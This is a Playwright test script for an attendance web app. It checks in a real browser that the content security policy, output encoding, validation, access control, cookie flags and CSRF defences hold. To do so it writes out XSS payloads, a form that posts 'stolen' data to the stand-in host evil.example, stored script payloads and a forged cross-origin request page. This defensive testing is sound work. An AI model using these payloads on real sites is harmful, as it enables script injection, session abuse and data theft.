// Real-browser security tests (headless Chrome). Proves what unit tests cannot: that the nonce-based CSP does not break any page,
// that injected script is refused by the browser, that stored payloads are inert, that the UI's own requests satisfy the strict
// server-side validation, and that cross-site request forgery is blocked in a genuine cross-origin scenario.
import http from "node:http";
import fs from "node:fs";
import { chromium } from "@playwright/test";

const BASE = process.env.APP_URL, REST = `${process.env.NEXT_PUBLIC_SUPABASE_URL}/rest/v1`, KEY = process.env.SERVICE_JWT, PASS = "e2e-password-123";
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const rest = async (path, init = {}) => {
  const r = await fetch(`${REST}/${path}`, { ...init, headers: { apikey: KEY, authorization: `Bearer ${KEY}`, "content-type": "application/json", prefer: "return=representation", ...(init.headers ?? {}) } });
  const t = await r.text(); return { status: r.status, body: t ? JSON.parse(t) : null };
};

const results = [];
async function test(name, fn) {
  const t0 = Date.now();
  try { await fn(); results.push({ name, ok: true, ms: Date.now() - t0 }); console.log(`  ✓ ${name}`); }
  catch (e) { results.push({ name, ok: false, ms: Date.now() - t0, error: e.message }); console.log(`  ✗ ${name}\n      ${e.message.split("\n")[0]}`); }
}
const assert = (cond, msg) => { if (!cond) throw new Error(msg); };

const browser = await chromium.launch({ headless: true, args: ["--no-sandbox", "--disable-dev-shm-usage"] });

/** A page that records every CSP violation and uncaught error. */
async function newPage(ctx) {
  const page = await ctx.newPage();
  page.csp = []; page.errors = [];
  await page.addInitScript(() => { window.__csp = []; document.addEventListener("securitypolicyviolation", (e) => window.__csp.push({ d: e.violatedDirective, b: e.blockedURI })); });
  page.on("console", (m) => { const t = m.text(); if (/Content Security Policy|Refused to (execute|load|apply|evaluate)/i.test(t)) page.csp.push(t.slice(0, 200)); });
  page.on("pageerror", (e) => page.errors.push(String(e).slice(0, 200)));
  page.on("dialog", (d) => d.accept());
  return page;
}
const violations = (page) => page.evaluate(() => window.__csp ?? []);
async function login(ctx, who) {
  const page = await newPage(ctx);
  await page.goto(`${BASE}/login`, { waitUntil: "networkidle" });
  await page.type("input[name=email]", `${who}@t.edu`); await page.type("input[name=password]", PASS);
  await Promise.all([page.waitForFunction(() => !location.pathname.startsWith("/login"), null, { timeout: 30000 }), page.click(SUBMIT)]);
  await sleep(500);
  return page;
}
const SUBMIT = "form button:not([type=button])";
const xp = (s) => `xpath=${s}`;
async function clickText(page, text, scope = "") { const el = await page.waitForSelector(xp(`${scope}//button[contains(normalize-space(.), "${text}")]`), { timeout: 10000 }); await el.click(); }

console.log(`\nBrowser security tests against ${BASE}\n`);

// ====================================================================================================================
console.log("A02/A05 — Content-Security-Policy in a real browser");
const anon = await browser.newContext();
await test("login page: enforcing CSP with a fresh nonce, no 'unsafe-inline' scripts, security headers present", async () => {
  const page = await newPage(anon);
  const res = await page.goto(`${BASE}/login`, { waitUntil: "networkidle" });
  const h = res.headers();
  const csp = h["content-security-policy"]; assert(csp, "Content-Security-Policy header missing (report-only?)");
  assert(!h["content-security-policy-report-only"], "should be enforcing, not report-only");
  const script = csp.split("; ").find((d) => d.startsWith("script-src"));
  assert(/'nonce-[A-Za-z0-9+/=]+'/.test(script) && !/unsafe-inline|unsafe-eval/.test(script), `script-src is weak: ${script}`);
  assert(csp.includes("frame-ancestors 'none'") && csp.includes("object-src 'none'"), "frame/object directives missing");
  for (const [k, v] of [["x-frame-options", "DENY"], ["x-content-type-options", "nosniff"], ["cross-origin-opener-policy", "same-origin"], ["cross-origin-resource-policy", "same-origin"]]) assert(h[k] === v, `${k}: ${h[k]}`);
  assert(h["strict-transport-security"]?.includes("max-age"), "HSTS missing"); assert(!h["x-powered-by"], "x-powered-by leaks the framework");
  const nonce = /'nonce-([^']+)'/.exec(script)[1];
  const tags = await page.evaluate(() => [...document.scripts].filter((s) => s.textContent || s.src).map((s) => ({ nonce: s.nonce || s.getAttribute("nonce") })));
  assert(tags.length > 0 && tags.every((t) => t.nonce === nonce), `every script must carry this response's nonce (${tags.length} scripts)`);
  assert((await violations(page)).length === 0 && page.csp.length === 0, `CSP violations while loading: ${JSON.stringify(await violations(page))}`);
  const nonce2 = /'nonce-([^']+)'/.exec((await page.goto(`${BASE}/login`)).headers()["content-security-policy"])[1];
  assert(nonce !== nonce2, "nonce must be different on every request");
});
await test("hydration works under the strict CSP: a wrong password shows the React-rendered error", async () => {
  const page = await newPage(anon);
  await page.goto(`${BASE}/login`, { waitUntil: "networkidle" });
  await page.type("input[name=email]", "admin@t.edu"); await page.type("input[name=password]", "wrong-password-xyz");
  await page.click(SUBMIT);
  const alert = await page.waitForSelector("[role=alert]", { timeout: 10000 });
  const text = await alert.evaluate((e) => e.textContent);
  assert(/don't match|invalid|incorrect/i.test(text), `unexpected message: ${text}`);
  assert(!/user not found|no such user|does not exist/i.test(text), "login error must not reveal whether the account exists");
  assert((await violations(page)).length === 0, "CSP violations during login");
});
await test("the browser refuses what a real XSS injects: inline handlers, javascript: URLs, srcdoc frames, off-site form posts, <base> hijacks", async () => {
  const page = await newPage(anon);
  await page.goto(`${BASE}/login`, { waitUntil: "networkidle" });
  // These go through the HTML parser exactly like attacker-controlled markup would (innerHTML sinks).
  await page.evaluate(() => {
    document.body.insertAdjacentHTML("beforeend", [
      '<img src="x" onerror="window.__xss1=1">',
      '<svg onload="window.__xss2=1"></svg>',
      '<input autofocus onfocus="window.__xss3=1">',
      '<iframe srcdoc="<script>parent.__xss4=1</script>"></iframe>',
      '<a id="evilA" href="javascript:window.__xss5=1">x</a>',
      '<form id="evilF" action="https://evil.example/steal" method="post"><input name="t" value="stolen"></form>',
      '<base href="https://evil.example/">',
      '<script>window.__xss6=1</script>',
    ].join(""));
    document.getElementById("evilA").click();
    document.getElementById("evilF").requestSubmit();
  });
  await sleep(1200);
  const ran = await page.evaluate(() => [1, 2, 3, 4, 5, 6].filter((n) => window["__xss" + n]));
  assert(ran.length === 0, `injected code EXECUTED: payloads ${ran}`);
  const base = await page.evaluate(() => document.baseURI);
  assert(!base.includes("evil.example"), `<base> hijacked relative URLs: ${base}`);
  const v = (await violations(page)).map((e) => e.d);
  assert(v.some((d) => d.startsWith("script-src")), `expected script-src violations, got ${JSON.stringify(v)}`);
  assert(v.some((d) => d.startsWith("form-action")), `off-site form post not blocked: ${JSON.stringify(v)}`);
  assert(v.some((d) => d.startsWith("base-uri")), `<base> not blocked: ${JSON.stringify(v)}`);
});
await test("static-looking pages (/offline, 404) are also nonce-protected and script-clean", async () => {
  for (const [path, status] of [["/offline", 200]]) {
    const page = await newPage(anon);
    const res = await page.goto(`${BASE}${path}`, { waitUntil: "networkidle" });
    assert(res.status() === status, `${path} status ${res.status()}`);
    assert(res.headers()["content-security-policy"]?.includes("nonce-"), `${path} lacks a nonce CSP`);
    assert((await violations(page)).length === 0, `${path}: ${JSON.stringify(await violations(page))}`);
  }
});

// ====================================================================================================================
console.log("\nA01/A05 — administrator portal: pages render, forms satisfy strict validation, stored payloads are inert");
const adminCtx = await browser.newContext();
let adminPage;
await test("admin signs in and every admin page renders with zero CSP violations or script errors", async () => {
  adminPage = await login(adminCtx, "admin");
  assert(new URL(adminPage.url()).pathname === "/admin", `landed on ${adminPage.url()}`);
  for (const [path, heading] of [["/admin", "Overview"], ["/admin/people", "People"], ["/admin/academics", "Academics"], ["/admin/review", "Review"]]) {
    await adminPage.goto(`${BASE}${path}`, { waitUntil: "networkidle" });
    const h1 = await adminPage.$eval("h1", (e) => e.textContent);
    assert(h1.includes(heading), `${path}: h1 was "${h1}"`);
    assert((await violations(adminPage)).length === 0, `${path} CSP violations: ${JSON.stringify(await violations(adminPage))}`);
  }
  assert(adminPage.errors.length === 0, `page errors: ${adminPage.errors}`);
});
await test("admin UI forms work end to end (the real UI payloads pass the new strict schemas)", async () => {
  await adminPage.goto(`${BASE}/admin/academics`, { waitUntil: "networkidle" });
  const sec = (title) => `//section[.//h2[normalize-space()="${title}"]]`;
  await (await adminPage.$(xp(`${sec("Student groups")}//input[@name="group_code"]`))).type("G9");
  await (await adminPage.$(xp(`${sec("Student groups")}//input[@name="name"]`))).type("Group Nine");
  await clickText(adminPage, "Add group", sec("Student groups"));
  await adminPage.waitForSelector("[role=status]", { timeout: 10000 });
  assert((await rest("student_groups?group_code=eq.G9&select=name")).body?.[0]?.name === "Group Nine", "group not stored");

  await (await adminPage.$(xp(`${sec("Lecture halls")}//input[@name="name"]`))).type("Hall Nine");
  await (await adminPage.$(xp(`${sec("Lecture halls")}//input[@name="latitude"]`))).type("29.85");
  await (await adminPage.$(xp(`${sec("Lecture halls")}//input[@name="longitude"]`))).type("31.33");
  await clickText(adminPage, "Add hall", sec("Lecture halls"));
  await sleep(1200);
  assert((await rest("halls?name=eq.Hall%20Nine&select=allowed_radius_meters")).body?.length === 1, "hall not stored");
});
await test("the 404 page (signed in) has a nonce CSP and no violations", async () => {
  const res = await adminPage.goto(`${BASE}/definitely-missing`, { waitUntil: "networkidle" });
  assert(res.status() === 404, `status ${res.status()}`);
  assert(res.headers()["content-security-policy"]?.includes("nonce-"), "404 lacks nonce CSP");
  assert((await violations(adminPage)).length === 0, JSON.stringify(await violations(adminPage)));
});
await test("hostile input typed into the UI is refused with a readable message and nothing is stored", async () => {
  await adminPage.goto(`${BASE}/admin/academics`, { waitUntil: "networkidle" });
  const sec = `//section[.//h2[normalize-space()="Student groups"]]`;
  await (await adminPage.$(xp(`${sec}//input[@name="group_code"]`))).type("G8");
  await (await adminPage.$(xp(`${sec}//input[@name="name"]`))).type("<img src=x onerror=alert(1)>");
  await clickText(adminPage, "Add group", sec);
  const alert = await adminPage.waitForSelector("[role=alert]", { timeout: 10000 });
  assert(/validation|invalid|must/i.test(await alert.evaluate((e) => e.textContent)), "no validation message shown");
  assert((await rest("student_groups?group_code=eq.G8")).body.length === 0, "hostile row was stored");
});
await test("stored XSS payloads in the audit log render as inert text (output encoding + CSP, two layers)", async () => {
  await rest("audit_logs", { method: "POST", body: JSON.stringify({ action: `<img src=x onerror=window.__xss=1>`, entity_type: `<svg onload=window.__xss=1>`, metadata: {} }) });
  await adminPage.goto(`${BASE}/admin/review`, { waitUntil: "networkidle" });
  const state = await adminPage.evaluate(() => ({
    injectedImg: !!document.querySelector('img[src="x"]'), injectedSvg: !!document.querySelector("svg[onload]"), ran: !!window.__xss,
    visible: document.body.textContent.includes("<img src=x onerror=window.__xss=1>"),
  }));
  assert(!state.injectedImg && !state.injectedSvg, "payload became real DOM elements (output NOT encoded)");
  assert(!state.ran, "payload executed");
  assert(state.visible, "payload should be shown literally as text");
});

// ====================================================================================================================
console.log("\nA01/A06 — lecturer flow through the real UI");
const lecCtx = await browser.newContext();
let lecPage, sessionId;
await test("lecturer starts a session from the form; the projector loads its QR through the API with no CSP violations", async () => {
  lecPage = await login(lecCtx, "prof");
  assert(new URL(lecPage.url()).pathname === "/lecturer", `landed on ${lecPage.url()}`);
  await lecPage.goto(`${BASE}/lecturer/sessions/new`, { waitUntil: "networkidle" });
  const qrCalls = []; lecPage.on("response", (r) => { if (/\/api\/sessions\/[^/]+\/qr/.test(r.url())) qrCalls.push(r.status()); });
  await Promise.all([lecPage.waitForFunction(() => /\/lecturer\/sessions\/[0-9a-f-]{36}\/projector/.test(location.pathname), null, { timeout: 30000 }), lecPage.click(SUBMIT)]);
  sessionId = /sessions\/([0-9a-f-]{36})/.exec(lecPage.url())[1];
  await sleep(2500);
  assert(qrCalls.length > 0 && qrCalls.every((s) => s === 200), `QR calls: ${qrCalls}`);
  assert(await lecPage.$("svg"), "QR code not rendered");
  assert((await violations(lecPage)).length === 0, `CSP violations: ${JSON.stringify(await violations(lecPage))}`);
  assert((await rest(`sessions?id=eq.${sessionId}&select=status`)).body[0].status === "active", "session not active in DB");
});
await test("control room: pause, resume and close work from the UI", async () => {
  await lecPage.goto(`${BASE}/lecturer/sessions/${sessionId}`, { waitUntil: "networkidle" });
  await clickText(lecPage, "Pause"); await sleep(1200);
  assert((await rest(`sessions?id=eq.${sessionId}&select=status`)).body[0].status === "paused", "pause failed");
  await clickText(lecPage, "Resume"); await sleep(1200);
  assert((await rest(`sessions?id=eq.${sessionId}&select=status`)).body[0].status === "active", "resume failed");
  await clickText(lecPage, "Close session"); await sleep(1800);
  assert((await rest(`sessions?id=eq.${sessionId}&select=status`)).body[0].status === "closed", "close failed");
  assert((await violations(lecPage)).length === 0, "CSP violations in control room");
});
await test("a staff member cannot open another staff member's session page", async () => {
  const taCtx = await browser.newContext(); const ta = await login(taCtx, "ta");
  const res = await ta.goto(`${BASE}/lecturer/sessions/${sessionId}`, { waitUntil: "networkidle" });
  assert(res.status() === 404, `status ${res.status()}`);
  await taCtx.close();
});

// ====================================================================================================================
console.log("\nA01 — CSRF in a genuine cross-origin scenario (logged-in lecturer visits an attacker's page)");
let attacker;
await test("forged state-changing requests from another origin are blocked and change nothing", async () => {
  // A forged request that is VALID in every respect (the lecturer really teaches this subject; the group has students): the ONLY thing
  // that can stop it is the CSRF defence. Without that defence this request would create a session.
  const subjects = (await rest("subjects?code=eq.NET201&select=id")).body[0].id, hall = (await rest("halls?name=eq.Hall%20A&select=id")).body[0].id, group = (await rest("student_groups?group_code=eq.G1&select=id")).body[0].id;
  const forged = JSON.stringify({ subjectId: subjects, groupIds: [group], hallId: hall, lateThresholdMinutes: 15 });
  let attackerHits = 0; const notes = [];
  attacker = http.createServer((req, res) => {
    attackerHits++;
    res.setHeader("content-type", "text/html");
    res.end(`<html><body>
      <form id="f" method="POST" action="${BASE}/api/sessions" enctype="text/plain"><input name='${forged.slice(0, -1)},"x":"' value='"}'></form>
      <script>
        document.getElementById("f").submit();
        fetch("${BASE}/api/sessions", { method: "POST", credentials: "include", mode: "no-cors", headers: { "content-type": "text/plain" }, body: ${JSON.stringify(forged)} });
        fetch("${BASE}/api/sessions", { method: "POST", credentials: "include", headers: { "content-type": "application/json" }, body: ${JSON.stringify(forged)} }).catch(() => {});
      </script></body></html>`);
  });
  await new Promise((resolve) => attacker.listen(3200, resolve)); // the attacker page must really be up before we visit it
  const before = (await rest("sessions?select=id")).body.length;
  const logBefore = fs.readFileSync(process.env.APP_LOG, "utf8").length;
  for (const origin of ["http://localhost:3200", "http://127.0.0.1:3200"]) { // same-site (sibling port) and cross-site
    const evil = await newPage(lecCtx);
    evil.on("request", (r) => { if (r.url().startsWith(BASE)) notes.push(`${origin} -> ${r.method()} ${r.url().replace(BASE, "")} [${r.resourceType()}]`); });
    evil.on("response", (r) => { if (r.url().startsWith(BASE)) notes.push(`   <- ${r.status()} ${r.url().replace(BASE, "")}`); });
    evil.on("requestfailed", (r) => notes.push(`   !! failed ${r.url().replace(BASE, "")}: ${r.failure()}`));
    evil.on("console", (m) => notes.push(`   console: ${m.text().slice(0, 160)}`));
    await evil.goto(origin, { waitUntil: "networkidle" }).catch(() => {});
    await sleep(1500); await evil.close();
  }
  console.log("      attack trace:\n        " + notes.join("\n        "));
  assert(attackerHits >= 2, `the attacker page was only loaded ${attackerHits} time(s): the attack did not actually run`);
  const after = (await rest("sessions?select=id")).body.length;
  assert(after === before, `forged request CREATED a session (${before} -> ${after})`);
  const fullLog = fs.readFileSync(process.env.APP_LOG, "utf8"); const log = fullLog.slice(logBefore);
  console.log(`      app log: ${logBefore} -> ${fullLog.length} bytes; tail: ${fullLog.replace(/\s+/g, " ").slice(-300)}`);
  assert(/"code":"csrf_blocked"|"code":"unsupported_media_type"/.test(log), `no rejection recorded in the security log; app log during attack (${log.length} bytes): ${log.replace(/\s+/g, " ").slice(0, 600)}`);
  assert(/"code":"csrf_blocked"/.test(log), "the same-origin check should be what stopped it (csrf_blocked not seen)");
});
attacker?.close();

// ====================================================================================================================
console.log("\nStudent session and cookies");
const stuCtx = await browser.newContext();
await test("student signs in; device cookie is HttpOnly + SameSite; pages are CSP-clean", async () => {
  const page = await login(stuCtx, "s1");
  const path = new URL(page.url()).pathname; assert(path.startsWith("/student"), `landed on ${page.url()}`);
  const cookies = await page.context().cookies();
  const device = cookies.find((c) => c.name === "attendance_device_binding");
  assert(device && device.httpOnly && /lax|strict/i.test(device.sameSite), `device cookie: ${JSON.stringify(device)}`);
  for (const p of ["/student", "/student/history", "/student/onboarding"]) { await page.goto(`${BASE}${p}`, { waitUntil: "networkidle" }); assert((await violations(page)).length === 0, `${p}: ${JSON.stringify(await violations(page))}`); }
});
await test("students are bounced from staff and admin pages", async () => {
  const page = (await stuCtx.pages())[0];
  for (const p of ["/admin", "/lecturer", "/admin/people"]) { await page.goto(`${BASE}${p}`, { waitUntil: "networkidle" }); assert(new URL(page.url()).pathname.startsWith("/student"), `${p} -> ${page.url()}`); }
});
await test("unauthenticated visitors are redirected to login and cannot see data or call the API", async () => {
  const page = await newPage(await browser.newContext());
  for (const p of ["/admin", "/lecturer/sessions/new", "/student/history"]) { await page.goto(`${BASE}${p}`, { waitUntil: "networkidle" }); assert(new URL(page.url()).pathname === "/login", `${p} -> ${page.url()}`); }
  const api = await page.evaluate(async (base) => { const r = await fetch(`${base}/api/student/dashboard`); return { status: r.status, text: await r.text() }; }, BASE);
  assert(api.status === 401 && !/profile|email/i.test(api.text), `API: ${api.status} ${api.text}`);
});

await browser.close();
const failed = results.filter((r) => !r.ok);
console.log(`\n${results.length - failed.length}/${results.length} browser tests passed`);
process.exit(failed.length ? 1 : 0);
